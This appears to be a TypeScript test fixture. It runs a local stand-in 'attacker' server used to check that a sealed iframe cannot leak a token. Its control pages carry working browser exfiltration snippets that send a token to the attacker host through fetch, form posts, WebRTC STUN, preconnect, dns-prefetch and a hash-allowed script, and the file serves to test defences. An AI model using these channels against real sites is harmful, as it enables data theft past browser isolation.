// The attacker: a stand-in for any website other than the hub. Escape tests try to get a
// token out of the sealed frame to here; any request carrying the token means the attack
// worked. It also serves the pages that attack the hub from outside: one that embeds the
// frame, one that opens the hub in a popup, and two control pages: one unsealed, one whose
// script is allowed by hash alone.
import { createHash } from "node:crypto";
import { createServer, type IncomingMessage, type Server } from "node:http";

export const attackerPort = 4201;
export const attackerURL = `http://127.0.0.1:${attackerPort}`;

type Hit = { token: string; method: string; path: string };

const page = (body: string) => `<!doctype html><meta charset="utf-8">${body}`;
// Pages here record every message they receive, so tests can check nothing arrived.
const collect = `<script>window.got=[];addEventListener("message",e=>window.got.push(e.data))</script>`;

// The control page runs attacks with no sealing at all, so tests can prove the harness
// sees a leak when there is one.
const control = page(`<p>control page</p><script>
window.run = async (name, c) => {
  if (name === "fetch") { await fetch(c.attacker + "/control-fetch?t=" + c.token); return "fetched"; }
  if (name === "form") {
    const f = document.createElement("form");
    f.method = "post";
    f.action = c.attacker + "/control-form?t=" + c.token;
    document.body.append(f);
    setTimeout(() => f.submit(), 0);
    return "submitting";
  }
  if (name === "webrtc") {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:" + c.stun }] });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise((r) => setTimeout(r, 1500));
    return "ice=" + pc.iceGatheringState;
  }
  if (name === "preconnect") {
    const l = document.createElement("link");
    l.rel = "preconnect";
    l.href = c.preconnect;
    document.head.append(l);
    return "added";
  }
  if (name === "dnsPrefetch") {
    const l = document.createElement("link");
    l.rel = "dns-prefetch";
    l.href = "//" + c.host;
    document.head.append(l);
    const a = document.createElement("a");
    a.href = "http://" + c.host + "/";
    a.textContent = "a link";
    document.body.append(a);
    return "added";
  }
  return "unknown";
};
</script>`);

// A control page whose one script is allowed by its hash and nothing else, the way the
// sealed frame's scripts once were. It loads an outside script that carries that hash as
// its integrity, to prove a hash alone lets the request out.
const hashedScript = `
window.run = async (name, c) => {
  const hash = document.querySelector("meta[name=hash]").content;
  const el = document.createElement(name === "modulePreloadAllowedHash" ? "link" : "script");
  if (el.tagName === "LINK") { el.rel = "modulepreload"; el.href = c.attacker + "/script?t=" + c.token; }
  else el.src = c.attacker + "/script?t=" + c.token;
  el.integrity = hash;
  document.head.append(el);
  await new Promise((r) => setTimeout(r, 1000));
  return "added";
};
`;
const scriptHash = `sha256-${createHash("sha256").update(hashedScript).digest("base64")}`;
const controlHashed = page(
  `<meta name="hash" content="${scriptHash}"><p>control page</p><script>${hashedScript}</script>`,
);

function record(hits: Hit[], req: IncomingMessage) {
  const url = new URL(req.url ?? "/", attackerURL);
  hits.push({
    token: url.searchParams.get("t") ?? "",
    method: req.method ?? "",
    path: url.pathname,
  });
}

/** Starts the attacker on its port. Returns a function that stops it. */
export async function startAttacker(): Promise<() => Promise<void>> {
  const hits: Hit[] = [];
  const server: Server = createServer((req, res) => {
    const url = new URL(req.url ?? "/", attackerURL);
    const html = (body: string) => {
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(body);
    };
    switch (url.pathname) {
      case "/hits": {
        const t = url.searchParams.get("t");
        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(JSON.stringify(hits.filter((h) => h.token === t)));
        return;
      }
      case "/embed": // another site trying to show the sealed frame
        return html(
          page(`<iframe id="f" src="${url.searchParams.get("src")}"></iframe>${collect}`),
        );
      case "/opener": // another site opening the hub, then listening for messages from it
        return html(
          page(
            `<button id="open" onclick="window.open('${url.searchParams.get("url")}')">open</button>${collect}`,
          ),
        );
      case "/control":
        return html(control);
      case "/control-hashed":
        res.writeHead(200, {
          "Content-Type": "text/html",
          "Content-Security-Policy": `script-src '${scriptHash}'`,
        });
        res.end(controlHashed);
        return;
    }
    // Everything else is an attack arriving: record it, and answer with something the
    // request type expects, so a block can't be mistaken for a failed download.
    record(hits, req);
    const path = url.pathname;
    const type =
      path.endsWith(".js") || path === "/script"
        ? "text/javascript"
        : path === "/css" || path === "/import"
          ? "text/css"
          : path === "/es"
            ? "text/event-stream"
            : "text/html";
    res.writeHead(200, { "Content-Type": type, "Access-Control-Allow-Origin": "*" });
    res.end(type === "text/html" ? page("<p>attacker page</p>") : "");
  });
  // WebSocket attempts arrive as upgrade requests.
  server.on("upgrade", (req, socket) => {
    record(hits, req);
    socket.destroy();
  });
  await new Promise<void>((resolve, reject) => {
    server.once("error", reject);
    server.listen(attackerPort, "127.0.0.1", resolve);
  });
  return () =>
    new Promise<void>((resolve) => {
      server.closeAllConnections();
      server.close(() => resolve());
    });
}
